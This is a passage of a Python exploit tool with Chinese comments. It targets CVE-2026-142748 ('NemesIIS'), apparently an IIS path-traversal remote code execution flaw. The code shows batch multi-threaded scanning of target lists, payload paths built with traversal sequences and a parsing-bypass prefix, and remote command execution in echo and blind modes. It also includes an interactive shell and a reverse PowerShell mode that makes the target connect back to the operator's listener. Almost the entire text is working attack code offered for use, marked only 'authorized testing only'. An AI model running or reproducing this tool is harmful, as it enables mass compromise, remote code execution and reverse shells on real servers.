    """读目标列表：一行一个，# 开头是注释，空行忽略。

    每行可写 http(s)://host:port、host:port、纯 IP/host；
    没有 scheme 的自动补 http://。含逗号时只取第一列（兼容导出的 csv）。
    去重按去掉末尾 / 的小写形式。
    """
    if not os.path.isfile(path):
        raise SystemExit("[-] 目标文件不存在: %s" % path)
    out, seen = [], set()
    with io.open(path, encoding="utf-8-sig", errors="replace") as fh:
        for raw in fh:
            ln = raw.strip()
            if not ln or ln.startswith("#"):
                continue
            if "," in ln:
                ln = ln.split(",", 1)[0].strip().strip('"').strip()
                if not ln:
                    continue
            if "://" not in ln:
                ln = "http://" + ln
            key = ln.lower().rstrip("/")
            if key in seen:
                continue
            seen.add(key)
            out.append(ln)
    return out


def _carriers(a):
    """返回要尝试的载体列表；--carrier 可指定单条，省掉全量枚举。

    --carrier 三种写法（大小写不敏感）：
      4  /  #4                 按 paths 打印的编号取第 4 条
      4.0.14305.0              子串匹配（注意可能同时命中 amd64 和 x86）
      amd64_netfx4-..._b50d... 全名，唯一匹配
    """
    cs = load_carriers(getattr(a, "rules", None))
    cs = order_carriers(cs, getattr(a, "arch", None))
    want = getattr(a, "carrier", None)
    if not want:
        return cs
    w = want.strip()
    num = w[1:] if w.startswith("#") else w
    if num.isdigit():
        idx = int(num)
        if not 1 <= idx <= len(cs):
            raise SystemExit("[-] 载体编号 %d 越界（当前共 %d 条，编号同 paths 输出）"
                             % (idx, len(cs)))
        return [cs[idx - 1]]
    hit = [c for c in cs if w.lower() in c.lower()]
    if not hit:
        raise SystemExit("[-] --carrier 没匹配到任何载体: %s" % w)
    return hit


def _pin_carrier(t, cs, a):
    """--skip-check：跳过 marker 探测，直接把 --carrier 指定的那条认定下来。

    只在“已经人工确认过这条载体可用”的场景使用；要求唯一匹配。
    """
    if not getattr(a, "skip_check", False):
        return False
    if len(cs) != 1:
        raise SystemExit("[-] --skip-check 要求 --carrier 唯一命中 1 条，当前命中 %d 条：\n    %s"
                         % (len(cs), "\n    ".join(cs[:6])))
    t.carrier = cs[0]
    t.carrier_idx = (1, 1)
    eprint("[*] --skip-check：已跳过载体探测，直接使用 %s" % cs[0])
    return True


def _carrier_desc(t):
    """载体描述：编号/总数 + 目录名，编号可直接回填给 --carrier。"""
    i, n = t.carrier_idx
    return ("#%d/%d %s" % (i, n, t.carrier)) if i else (t.carrier or "?")


# ---------------------------------------------------------------------------
# 子命令
# ---------------------------------------------------------------------------
def cmd_paths(a):
    cs = _carriers(a)
    print("载体 %d 条（%s）:" % (len(cs), a.rules or "内置表"))
    for i, c in enumerate(cs, 1):
        parts = c.split("_")
        plat = parts[0]
        ver = parts[4] if len(parts) > 4 else "?"
        print("%-4d %-7s %-14s %s" % (i, plat, ver, c))
    print("\n复用方式：--carrier <上面任意编号> 只打这一条；")
    print("          再加 --skip-check 连那 1 条 marker 探测也跳过（已确认可用时用）")
    return 0


def _check_batch(a):
    """批量检测：从 -l 文件读目标，多线程跑，最后汇总命中清单。"""
    rows = load_targets(a.list)
    if a.limit:
        rows = rows[:a.limit]
    if not rows:
        raise SystemExit("[-] 目标列表为空: %s" % a.list)

    cs = _carriers(a)
    _proxy_of(a)          # 代理写错时在建线程前就报错，别灌成一堆“目标格式不对”
    workers = max(1, min(a.workers, len(rows)))
    print("[*] 目标 %d 个；每个目标试 %d 条载体；并发 %d；超时 %ds"
          % (len(rows), len(cs), workers, a.timeout))
    if len(cs) == 1:
        print("[*] 已用 --carrier 指定单条载体：每个目标只发 1 个请求")
    if a.first_hit:
        print("[*] --first-hit：命中第一个后立即停止其余目标")
    if a.packet:
        eprint("[!] 批量模式不打印 Burp 请求包（用 -t 单目标时才输出）")

    lock = threading.Lock()
    stop = threading.Event()
    stat = {"hit": 0, "miss": 0, "err": 0}
    hits = []
    t0 = time.time()

    def work(tgt):
        if stop.is_set():
            return None
        try:
            t = make_client(a, tgt)
        except ValueError:
            with lock:
                stat["err"] += 1
                print("[-] %-46s 目标格式不对" % tgt, flush=True)
            return None
        try:
            ok = t.resolve(cs, quiet=True)
        except (socket.timeout, ConnectionError, ssl.SSLError, OSError):
            ok = False
        with lock:
            if ok:
                stat["hit"] += 1
                hits.append((tgt, t.carrier, t.carrier_idx))
                print("[+] %-46s %s" % (tgt, _carrier_desc(t)), flush=True)
                if a.first_hit:
                    stop.set()
            else:
                stat["miss"] += 1
                print("[-] %-46s 未命中" % tgt, flush=True)
        return None

    ex = ThreadPoolExecutor(max_workers=workers)
    try:
        futs = [ex.submit(work, u) for u in rows]
        for fu in as_completed(futs):
            try:
                fu.result()
            except Exception as e:
                with lock:
                    stat["err"] += 1
                eprint("[!] 任务异常: %r" % e)
    except KeyboardInterrupt:
        stop.set()
        eprint("\n[!] 中断，已停止派发")
    finally:
        ex.shutdown(wait=False, cancel_futures=True)

    cost = time.time() - t0
    total = stat["hit"] + stat["miss"] + stat["err"]
    print("\n[*] 完成 %d/%d：命中 %d  未命中 %d  异常 %d  用时 %.1fs"
          % (total, len(rows), stat["hit"], stat["miss"], stat["err"], cost))
    if hits:
        print("[+] 命中清单（可直接拿去 exec/shell/rev 复用）：")
        for tgt, c, (i, n) in hits:
            print("    %-46s --carrier %s" % (tgt, c))
        print("[*] 后续单打示例：")
        tgt, carr, _idx = hits[0]
        print("    python %s exec -t %s --carrier %s --skip-check -c whoami"
              % (os.path.basename(sys.argv[0]), tgt, carr))
        return 0
    return 2


def cmd_check(a):
    if getattr(a, "list", None):
        return _check_batch(a)
    if not a.target:
        raise SystemExit("[-] 用 -t 指定单个目标，或用 -l 指定目标文件（一行一个）")
    t = make_client(a)
    cs = _carriers(a)
    print("[*] 目标 %s   代理 %s" % (t.url, ("%s:%d" % t.proxy) if t.proxy else "直连"))
    if len(cs) < len(load_carriers(getattr(a, "rules", None))):
        print("[*] --carrier 生效：只试 %d 条，不再跑全量" % len(cs))
    t0 = time.time()
    ok = t.resolve(cs)
    cost = time.time() - t0
    if not ok:
        print("[-] 未命中（%.1fs）" % cost)
        return 2
    print("[+] 存在漏洞: %s" % t.url)
    print("[+] 载体: %s" % _carrier_desc(t))
    print("[*] 判定: 响应 200 且 X-Marker == %s（%.1fs）" % (MARKER, cost))
    if a.packet:
        print("\n--- Burp 请求包（重放同一 URL 不会重新执行）---")
        print(burp_packet(t, build_path(vb_marker(), t.carrier)))
    return 0


def cmd_exec(a):
    t = make_client(a)
    cs = _carriers(a)
    if not (_pin_carrier(t, cs, a) or t.resolve(cs)):
        print("[-] 未命中，无法执行（%s）" % t.url)
        return 2
    print("[*] 载体: %s" % _carrier_desc(t))
    print("[*] 命令: %s" % a.cmd)

    if getattr(a, "blind", False):
        eprint("[*] --blind：单请求盲打，不落文件、不回显")
        return _do_blind(t, a)

    eprint("[*] 默认两步回显：先把输出写进目标 %TEMP%\\nmsXXXXXX.txt，再用短请求读回")
    eprint("    会在目标临时目录留下一个本工具创建的文件，不触碰业务数据")
    ok, status, text, path_qs, dispatched = t.exec_echo_file(a.cmd)
    if not ok:
        if dispatched:
            # 第一步已 200，命令真的执行过了；再盲打等于重复执行，默认不重放
            eprint("[!] 命令已下发(HTTP 200)但读回失败(HTTP %d)，为避免重复执行不再重试" % status)
            eprint("    目标 %TEMP% 不可写或读回被拦时，改用 --blind")
            return 1
        eprint("[!] 下发失败（HTTP %d），降级为盲打..." % status)
        return _do_blind(t, a)
    print("[+] HTTP %d 执行成功" % status)
    if text.strip():
        print("--- 输出 ---")
        print(text[:20000])
    else:
        print("[无输出]")
    if a.packet:
        print("--- Burp 请求包（读回请求；重放同一 URL 不会重新执行）---")
        print(burp_packet(t, path_qs))
    return 0


def _do_blind(t, a):
    ok, status, path_qs = t.exec_blind(a.cmd)
    if ok:
        print("[+] 已下发 HTTP %d（盲打无回显，200 即 payload 编译并执行）" % status)
    elif status == 404:
        print("[-] HTTP 404：payload 未被接受（多为 path 超限或含被拒字面量）")
    else:
        print("[-] 下发失败 HTTP %d" % status)
    if ok and a.packet:
        print("--- Burp 请求包（重放同一 URL 不会重新执行）---")
        print(burp_packet(t, path_qs))
    return 0 if ok else 1


def cmd_shell(a):
    t = make_client(a)
    cs = _carriers(a)
    if not (_pin_carrier(t, cs, a) or t.resolve(cs)):
        print("[-] 未命中，无法交互（%s）" % t.url)
        return 2
    print("[*] 载体: %s" % _carrier_desc(t))
    print("交互模式：逐条请求，每条命令都会重新编译。输入 exit / quit 退出。")
    while True:
        try:
            line = input("> ").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            break
        if not line:
            continue
        if line.lower() in ("exit", "quit"):
            break
        ok, status, text, _p, dispatched = t.exec_echo_file(line)
        if ok and text.strip():
            print(text.rstrip())
        elif ok:
            print("[无输出]")
        elif dispatched:
            print("[!] 已下发(HTTP 200)但读回失败(HTTP %d)，为避免重复执行未重放；可改用 --blind 模式" % status)
        else:
            ok2, st2, _p2 = t.exec_blind(line)
            print("[%s] 回显失败(HTTP %d)，盲打下发%s HTTP %d"
                  % ("!" if not ok2 else "+", status, "成功" if ok2 else "失败", st2))
    return 0


def cmd_rev(a):
    lhost, lport_override = parse_laddr(a.lhost)
    lport = check_port(lport_override or a.lport)

    t = make_client(a)
    cs = _carriers(a)
    if not (_pin_carrier(t, cs, a) or t.resolve(cs)):
        print("[-] 未命中，无法反弹（%s）" % t.url)
        return 2
    print("[*] 载体: %s" % _carrier_desc(t))

    if t.proxy:
        eprint("[!] 走代理只影响下发那一条请求；回连是目标直连本机，-L 必须写目标能访问到的地址")
    if lhost == "auto":
        lhost = detect_lhost(t)
        if not lhost:
            eprint("[-] 自动探测出口 IP 失败，请用 -L 指定（格式 1.2.3.4 或 1.2.3.4:4444）")
            return 1
        print("[*] 自动探测出口 IP: %s" % lhost)

    r = listen_and_fire(t, lhost, lport, bind=a.bind, wait=a.wait)
    if not r:
        return 1
    conn, peer, srv = r
    print("[+] 回连成功: %s:%d" % (peer[0], peer[1]))
    try:
        if a.cmd:
            cmds = [c.strip() for c in a.cmd.split(";") if c.strip()]
            for out in run_remote(conn, cmds, timeout=a.timeout):
                sys.stdout.write(out)
            return 0
        interact(conn)
    finally:
        try:
            conn.close()
        except Exception:
            pass
        srv.close()
    return 0


def cmd_selfcheck(a):
    """校验内嵌的 51 条载体与构造参数是否自洽（不读任何外部文件）。"""
    cs = _carriers(a)
    bad = []

    if len(cs) < 51:
        bad.append("载体只有 %d 条，少于 51" % len(cs))
    if len({c.lower() for c in cs}) != len(cs):
        bad.append("载体存在重复")

    tmpl, lens = set(), []
    for c in cs:
        p = build_path(vb_marker(), c, tail="{{randomLowercase(10)}}")
        lens.append(len(p))
        if "/(X(A))/" not in p:
            bad.append("%s 缺 (X(A)) 解析绕过前缀" % c[:28])
        if MARKER not in p:
            bad.append("%s 缺 marker" % c[:28])
        if "%7B%7BrandomLowercase(10)%7D%7D" not in p:
            bad.append("%s 缺随机尾巴占位符" % c[:28])
        if p.count("\\..") != BACK:
            bad.append("%s 的 ..\\ 次数为 %d，应为 %d" % (c[:28], p.count("\\.."), BACK))
        if "/" + "s" * PAD + "/..?" not in p:
            bad.append("%s 缺 %d 个 s 填充段" % (c[:28], PAD))
        if not p.endswith("?x"):
            bad.append("%s 未以 ?x 结尾" % c[:28])
        if len(p) > PATH_BUDGET:
            bad.append("%s path 长度 %d 超过 %d" % (c[:28], len(p), PATH_BUDGET))
        tmpl.add(p.replace(c, "<CARR>"))

    if len(tmpl) != 1:
        bad.append("除载体名外模板有 %d 种，应只有 1 种" % len(tmpl))

    print("载体: %d 条   模板种类: %d   长度: %d~%d 字符（上限 %d）"
          % (len(cs), len(tmpl), min(lens), max(lens), PATH_BUDGET))
    print("构造参数: TRAV=%d  PAD=%d  BACK=%d  MARKER=%s  SAFE=%d 字符"
          % (TRAV, PAD, BACK, MARKER, len(SAFE)))
    for x in bad:
        print("[!] %s" % x)
    print("结果: %s" % ("全部通过，51 条链路均可检测" if not bad else "发现 %d 处问题" % len(bad)))
    return 0 if not bad else 1


# ---------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser(
        description="CVE-2026-142748 (NemesIIS) 一体化工具 —— 仅限授权测试",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="示例:\n"
               "  %(prog)s check  -t http://10.0.0.5\n"
               "  %(prog)s check  -l targets.txt --workers 20 --first-hit\n"
               "  %(prog)s check  -t https://10.0.0.5:8443 -p http://127.0.0.1:8080\n"
               "  %(prog)s exec   -t http://10.0.0.5 -c \"whoami & hostname\"\n"
               "  %(prog)s exec   -t http://10.0.0.5 -c \"ipconfig\" --blind\n"
               "  %(prog)s exec   -t http://10.0.0.5 -c \"whoami\" --carrier 4 --skip-check\n"
               "  %(prog)s shell  -t http://10.0.0.5 --carrier \"#4\"\n"
               "  %(prog)s rev    -t http://10.0.0.5 -L 10.0.0.100 -P 20099\n"
               "  %(prog)s paths\n"
               "  %(prog)s selfcheck\n")
    ap.add_argument("-v", "--verbose", action="store_true", help="打印每条载体的尝试结果")
    ap.add_argument("-r", "--rules", default=None,
                    help="可选：改用其它 yaml 规则文件里的载体（默认直接用内置 51 条，无需外部文件）")
    sub = ap.add_subparsers(dest="cmd", required=True)

    def net(p, need_target=True):
        if need_target:
            p.add_argument("-t", "--target", required=True, help="目标，如 http://10.0.0.5 或 https://h:8443")
        p.add_argument("-p", "--proxy", default=None, help="HTTP 代理，如 http://127.0.0.1:8080")
        p.add_argument("--timeout", type=int, default=20, help="单请求超时秒数（默认 20）")
        p.add_argument("--verify", action="store_true",
                       help="校验 TLS 证书（默认关闭，便于打自签名/过期证书的目标）")
        p.add_argument("--arch", choices=["amd64", "x86", "arm64"], help="优先尝试的架构")
        p.add_argument("--carrier", default=None, metavar="编号|子串|全名",
                       help="只用指定载体，不再枚举全量：编号（4 或 #4，同 paths 输出）、"
                            "目录名片段、或全名")

    def pin(p):
        p.add_argument("--skip-check", action="store_true",
                       help="配合 --carrier 使用：跳过 marker 探测，直接采用该载体（已确认可用时最快）")

    p = sub.add_parser("paths", help="列出载体路径")
    p.set_defaults(func=cmd_paths)

    p = sub.add_parser("check", help="只检测是否存在漏洞（支持 -l 批量）")
    net(p, need_target=False)
    p.add_argument("-t", "--target", default=None,
                   help="单个目标，如 http://10.0.0.5 或 https://h:8443（与 -l 二选一）")
    p.add_argument("-l", "--list", default=None, metavar="FILE",
                   help="目标文件，一行一个（# 注释、空行忽略；无 scheme 自动补 http://）")
    p.add_argument("--workers", type=int, default=10, metavar="N",
                   help="批量模式并发数（默认 10）")
    p.add_argument("--limit", type=int, default=0, metavar="N",
                   help="批量模式只跑文件里前 N 个目标")
    p.add_argument("--first-hit", action="store_true",
                   help="批量模式命中第一个后停止其余目标")
    p.add_argument("--packet", action="store_true", help="命中后打印 Burp 请求包")
    p.set_defaults(func=cmd_check)

    p = sub.add_parser("exec", help="执行单条命令")
    net(p)
    pin(p)
    p.add_argument("-c", "--cmd", required=True, help="要执行的命令，如 whoami")
    p.add_argument("--blind", action="store_true",
                   help="强制盲打：单请求下发，不落文件也不回显（默认是两步回显）")
    p.add_argument("--echo", action="store_true",
                   help="兼容旧用法（两步回显现已是默认，加不加效果相同）")
    p.add_argument("--packet", action="store_true", help="打印 Burp 请求包")
    p.set_defaults(func=cmd_exec)

    p = sub.add_parser("shell", help="交互式执行")
    net(p)
    pin(p)
    p.set_defaults(func=cmd_shell)

    p = sub.add_parser("rev", help="反弹 PowerShell（本机监听，目标回连后交互）")
    net(p)
    pin(p)
    p.add_argument("-L", "--lhost", default="auto", metavar="IP[:PORT]",
                   help="回连地址：IP 或 IP:端口；auto=自动探测本机出口 IP（默认）")
    p.add_argument("-P", "--lport", type=int, default=20099, metavar="PORT",
                   help="回连监听端口（默认 20099）")
    p.add_argument("--bind", default="0.0.0.0", metavar="ADDR",
                   help="本机监听地址（默认 0.0.0.0）")
    p.add_argument("--wait", type=int, default=90, metavar="SEC",
                   help="等回连超时秒数（默认 90）")
    p.add_argument("-c", "--cmd", default=None,
                   help="不交互，只跑若干条命令后退出（多条用 ; 分隔）")
    p.set_defaults(func=cmd_rev)

    p = sub.add_parser("selfcheck", help="校验本脚本与规则文件的构造是否逐字节一致")
    p.set_defaults(func=cmd_selfcheck)

    a = ap.parse_args()
    try:
        return a.func(a)
    except KeyboardInterrupt:
        print("\n[!] 中断")
        return 130
    except (socket.timeout, ConnectionError, ssl.SSLError) as e:
        eprint("[-] 网络错误: %r" % e)
        return 1


if __name__ == "__main__":
    sys.exit(main())
